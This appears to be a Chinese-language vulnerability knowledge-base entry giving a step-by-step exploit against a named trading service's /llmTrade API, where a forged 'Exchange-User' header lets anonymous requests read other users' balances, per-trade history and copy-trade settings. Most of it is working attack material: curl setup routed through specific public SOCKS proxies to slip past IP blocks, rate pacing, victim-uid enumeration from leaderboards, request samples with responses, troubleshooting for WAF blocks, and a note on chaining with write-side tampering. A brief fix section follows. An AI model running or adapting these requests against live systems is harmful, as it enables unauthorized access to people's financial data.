# Aivora /llmTrade 直连 api.aivora.com：Exchange-User 自报头跨用户读逐笔成交流水 + 账户余额（含 ghost uid 负控）

## 一句话结论

`api.aivora.com` 的 `/llmTrade/*` 用户侧 handler 把客户端自报的 HTTP 头 `Exchange-User`（int64）
当作**唯一身份**：无 Cookie、无 Token、无签名、不校验 uid 归属。匿名者仅切换该头的值即可：

- `GET /llmTrade/aiba/user/getAccount?acId=3` → 目标用户的 AI 交易账户余额
  （`initBalance` / `availableBalance`）；
- `POST /llmTrade/user/trade/history/list` body `{"acId":"3","currentPage":1,"pageSize":50}`
  → 目标用户的**逐笔成交流水**（`modelName` / `tradePair` / `side` / `openPrice` / `closePrice` /
  `profit` / `openTime`）；
- `GET /llmTrade/user/trade/copyTrade/info?acId=3&modelId=4` → 目标用户的跟单配置（同 KB 1064）。

本条的价值在**闭环证据**：真实 uid 返回非零余额，而 ghost uid（`999999999999` / `-1`）返回全零 /
空列表，证明服务端是按自报 id 真实取数，不是"任何头都给同一份兜底数据"。

## 与既有条目的分工（先看这里，别重复手搓）

| 利用点 | 已有条目 | 本条补充 |
|---|---|---|
| `copyTrade/info` 读他人跟单记录（investAmount/盈亏/起止） | **KB 1064**（task#2，ws 边缘信道，含 ghost uid 三态对照） | 仅作链路完整性各发一次，不重复展开 |
| `balance` / `statistics` 读他人 AIBA 余额与收益曲线 | **KB 1068**（task#2，ws + XFH 信道） | 换到 `api.aivora.com` 直连信道 + `getAccount` 端点 |
| `model/statistics`（2,089,407B / 18,168 点）、`model/trade/signal`（15,297 条）、`model/position/top/list` 匿名读 | **KB 1067 / 1069** | 无（同结论，直接复用） |
| `api.aivora.com` 整片无鉴权 + `exchange-user` 头自报身份（但只证到零值） | **KB 1131**（task#1，其"定性边界"明确留了"跨用户数据分叉需另找 handler"） | **本条把该遗留项关掉**：真实 uid 非零余额 + ghost 全零负控 |
| **`user/trade/history/list` 逐笔成交流水读** | **无** | 本条独有，含字段清单与请求样例 |

## 前置条件

1. `api.aivora.com:443` **应用层**可达。直连常被边缘按客户端 IP 回
   `403`（openresty / `Forbid_code 020100`），需换 socks 出口（**远端 DNS**，即 `socks4a`/`socks5h` 行为），
   本环境用 `72.194.42.156:4145` 或 `199.102.107.145:4145`；逐发间隔 **≥1.9s**。
2. 零账号、零 Token、零 Cookie、零签名。伪装头照 App 抄：`platform: ANDROID`、
   `exchange-device-id: <任意 uuid>`、`Content-Type: application/json`。
3. 一个**真实且已加入活动**的 uid（例如 `10061`）。uid 池从匿名排行接口取，无需爆破。
4. 本机有 TUN / fake-IP / 全局代理时，curl 必须 `--noproxy '*'` 或显式 `-x socks4a://...`；
   python 用 `trust_env=False` + `verify=False`，否则拿到本地代理/CDN 边缘的假响应（最常见假阴性）。

## 复现

```bash
export ALL_PROXY= http_proxy= https_proxy=
BASE=https://api.aivora.com
SOCK=<EXIT_IP>:4145
UID=<VICTIM_UID>          # 例：10061
AC=3

H=( -H 'Content-Type: application/json'
    -H 'platform: ANDROID'
    -H "exchange-device-id: $(uuidgen 2>/dev/null || echo $RANDOM$RANDOM)" )

req() { sleep 2; curl -sS -k --noproxy '*' -x "socks4a://$SOCK" "${H[@]}" "$@"; }
```

### 第 0 步 · 信道正控（必做）

```bash
req "$BASE/llmTrade/"
# → 200 / 31B 纯文本：llm-trade job executor running.
```

另可用 `GET /llmTrade/zzz-rand` → `500 / 0B` 证明没有全捕获兜底。

### 第 1 步 · 匿名拿真实 uid 池（零身份头）

```http
POST /llmTrade/user/trade/position/sort/list HTTP/1.1
Host: api.aivora.com
Content-Type: application/json
platform: ANDROID

{"acId":"3","currentPage":1,"pageSize":50}
```

实测：`200` / 2917B

```json
{"code":"200","msg":"success","succ":true,
 "data":{"totalNum":15,"items":[
   {"userId":10061,"userName":"<REDACTED_USER>","modelName":"OPENAI","roi":-0.0065,"totalProfit":-65.18},
   {"userId":10013,"userName":"<REDACTED_USER>","...":"..."}]}}
```

判据：`code=200` + `items[].userId` 为真实 uid + 含 `roi` / `totalProfit`。
（`acId` 换 `1/2/3` 可拿不同分片的用户池。）

### 第 2 步 · 越权读余额（真实 uid）

```http
GET /llmTrade/aiba/user/getAccount?acId=3 HTTP/1.1
Host: api.aivora.com
Exchange-User: 10061
platform: ANDROID
```

实测：`200` / 119B

```json
{"code":"200","msg":"success",
 "data":{"initBalance":10000.00000000,"availableBalance":<非零，示例 1.0e9 量级>},
 "succ":true}
```

判据：`code=200` + `initBalance` 非零（活动初始额度 10000）+ `availableBalance` 非零。
同一请求体只换这一个头，数值随之改变 ⇒ 身份完全由该头决定。

### 第 3 步 · 负控（本条关键，别省）

```http
GET /llmTrade/aiba/user/getAccount?acId=3 HTTP/1.1
Host: api.aivora.com
Exchange-User: 999999999999
platform: ANDROID
```

实测：`200` / 88B / `sha16=3dea7e38e21a310e`

```json
{"code":"200","msg":"success","data":{"initBalance":0,"availableBalance":0},"succ":true}
```

`Exchange-User: -1` 同样全零。判据：**存在 uid 回真实值、ghost uid 回全零**，
说明 handler 是按自报 id 查库，不是"任何头都回同一份数据"，也不是请求未生效。
（这一步正好补上 KB 1131 当时只能证明"身份可伪造、值为零"的缺口。）

### 第 4 步 · 越权读逐笔成交流水（本条独有）

```http
POST /llmTrade/user/trade/history/list HTTP/1.1
Host: api.aivora.com
Exchange-User: 10061
Content-Type: application/json

{"acId":"3","currentPage":1,"pageSize":50}
```

实测：`200` / 11183B

```json
{"code":"200","msg":"success","succ":true,
 "data":{"items":[
   {"id":128640,"modelName":"QWEN","tradePair":"BNBUSDT","side":"SHORT",
    "openPrice":829.55,"closePrice":865.71,
    "profit":-15.6923633295160021,"openTime":1766707185000},
   {"...":"..."}]}}
```

判据：`data.items[]` 非空且含 `tradePair` / `side` / `openPrice` / `closePrice` / `profit` / `openTime`。
对照：`Exchange-User: 999999999999`（ghost）→ `200 / 119B` 空列表。
注意 `pageSize` 可放大（例 50→500），返回体随记录数线性增长，是"服务端真查库"的旁证。

### 第 5 步 · 跟单配置（同 KB 1064，链路闭环，一次即可）

```http
GET /llmTrade/user/trade/copyTrade/info?acId=3&modelId=4 HTTP/1.1
Host: api.aivora.com
Exchange-User: 10061
platform: ANDROID
```

实测：`200` / 391B

```json
{"code":"200","msg":"success",
 "data":{"id":116,"acId":3,"userId":10061,"modelName":"QWEN","modelId":4,
         "investAmount":0,"remainingBalance":-999999999,
         "status":"ACTIVE","followStartTime":1794197339000},"succ":true}
```

判据：`data.userId` 与自报头一致、`status=ACTIVE`；ghost uid → `data:null`。

### 第 6 步 · 匿名批量导出模型数据（同 KB 1067/1069，只做旁证）

```http
POST /llmTrade/model/statistics HTTP/1.1
Host: api.aivora.com
Content-Type: application/json

{"acId":3,"modelId":4,"timeType":"ALL"}
```

实测：`200` / **2,089,407B**，18,168 个 `{modelId, modelName, profit, roi, itemDate}` 时间点。

```http
POST /llmTrade/model/trade/signal   {"currentPage":1,"pageSize":1000,"acId":3,"modelId":4}
GET  /llmTrade/model/position/top/list
GET  /llmTrade/model/position/total
```

实测：分别为 `200 / 123,845B（totalNum=15,297）`、`2,676B 实时持仓`、`5 个模型盈亏`。
这些**连 Exchange-User 都不需要**，属公开匿名面，细节直接看 KB 1067 / 1069。

## 判据汇总

1. **信道合法**：`GET /llmTrade/` → 200 文本正控通过；`/llmTrade/zzz-rand` → 500/0B，排除兜底。
2. **身份取自头**：同一 URL、同一 body，仅 `Exchange-User` 变化即改变返回数据。
3. **越权成立**：真实 uid → 非零 `availableBalance`、非空 `history/list items`、
   `copyTrade/info data.userId` 与自报头一致。
4. **排除"任意头都给数据"**：ghost uid `999999999999` / `-1` → 余额全零、history 空列表、
   copyTrade `data:null`。三面对照同一结论。
5. **排除静态缓存**：同一 uid 重复请求 sha 一致；换 uid 结果不同；
   `pageSize` 增大时响应体线性增长。

## 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / 0B、`Forbid_code 020100` | 直连被边缘按客户端 IP 拒 | 换 socks 出口（`socks4a` 远端解析），≥1.9s/发 |
| curl exit 000 / 空响应 | 出口 TLS 抖动或频控 | 换出口、加 `--retry 3 --retry-delay 4` |
| 404 / 548B | 路径拼错 / 加了 `/partners/api` 前缀 | `/llmTrade/...` 原样，别套 partners 前缀 |
| 返回 HTML/SPA | 落错 vhost（本服务直连 api 域名即可，不需要 XFH） | 核对 `Host: api.aivora.com` |
| `code=10000 benefit.user_not_login` | 漏 `Exchange-User` 头 | 补头 |
| 余额全零 / history 空列表 | 该 uid 未 join 活动或确无数据 | **不要判负**，换真实已 join 的 uid（10061/10013/10015 一类）与 acId 1/2/3 |
| `code=10095 benefit.aiba_not_join` | 该 uid 未加入当前活动（`profit`、`join` 类接口常见） | 换 uid / 换活动 |
| 写面 403 | `/llmTrade/model`、`/strategy`、`/aiba/inner/*` 被 CW WAF 拦 | 正常，不要据此否定读面结论 |

## 影响与边界

- 匿名跨用户读取：**账户余额（initBalance/availableBalance）**、**逐笔成交流水**（交易对/方向/开平价/平仓价/单笔盈亏/时间）、
  **跟单配置**（投资额/剩余余额/状态/跟单起始）。交易流水可反推策略、持仓与盈亏，属资金级信息泄露。
- 用户池来自同一服务的匿名排行接口（15 个/分片），无需爆破即可规模化。
- 本轮**只读**：写面 `/model`、`/strategy`、`/aiba/inner/signal/push` 全部 `403/0B`（CW WAF）；
  `join` ghost uid → `code=10094 aiba_activity_end`；`close/position` ghost → `HTTP 500/0B`，
  **未观察到任何状态变更**。不要声称已动账。
- 与 KB 1037（写面 `copyTrading` / `modify/copyTrade`）串联后，才是"枚举 uid → 读资金与流水 → 改他人跟单记录"的完整链。

## 修复方向

- `Exchange-User` 只能作为**辅助**标识，且必须与可验证会话（Token / 签名 / mTLS）绑定；
  uid 一律取自服务端会话上下文。
- `getAccount`、`history/list`、`copyTrade/info` 按 `(会话 userId, acId, modelId)` 强制过滤并做属主校验。
- 匿名排行类接口应只返回展示所需字段，避免直接喂出可自报的 uid 池。

## 关联

- 读私有跟单记录（含 ghost 三态对照）：KB **1064**
- 资金读面 balance/statistics（ws + XFH 信道）：KB **1068**
- model 数据面匿名读（signal/statistics）：KB **1067**、持仓簿：KB **1069**
- api 直连整片无鉴权 + 匿名触发生产作业 + 身份头可伪造：KB **1131**（本条关闭其遗留缺口）
- 同模块写面：KB **1037**
- 信道方法论：KB **1025**（curl 经 SOCKS 时 `--resolve` 只在 socks5:// 本地 DNS 生效）、KB **1089**（该资产族源站/CDN 信道校准）

## 实测产物

2026-11-10（UTC+8），Windows + python313 requests（`trust_env=False` / `verify=False`），
经 `socks4a 72.194.42.156:4145` 与 `199.102.107.145:4145`，全程零 Cookie / 零 Token / 零签名。
产物：`probe4.jsonl`、`probe5.py`、`data_*.bin`（模型/信号/统计原始响应）。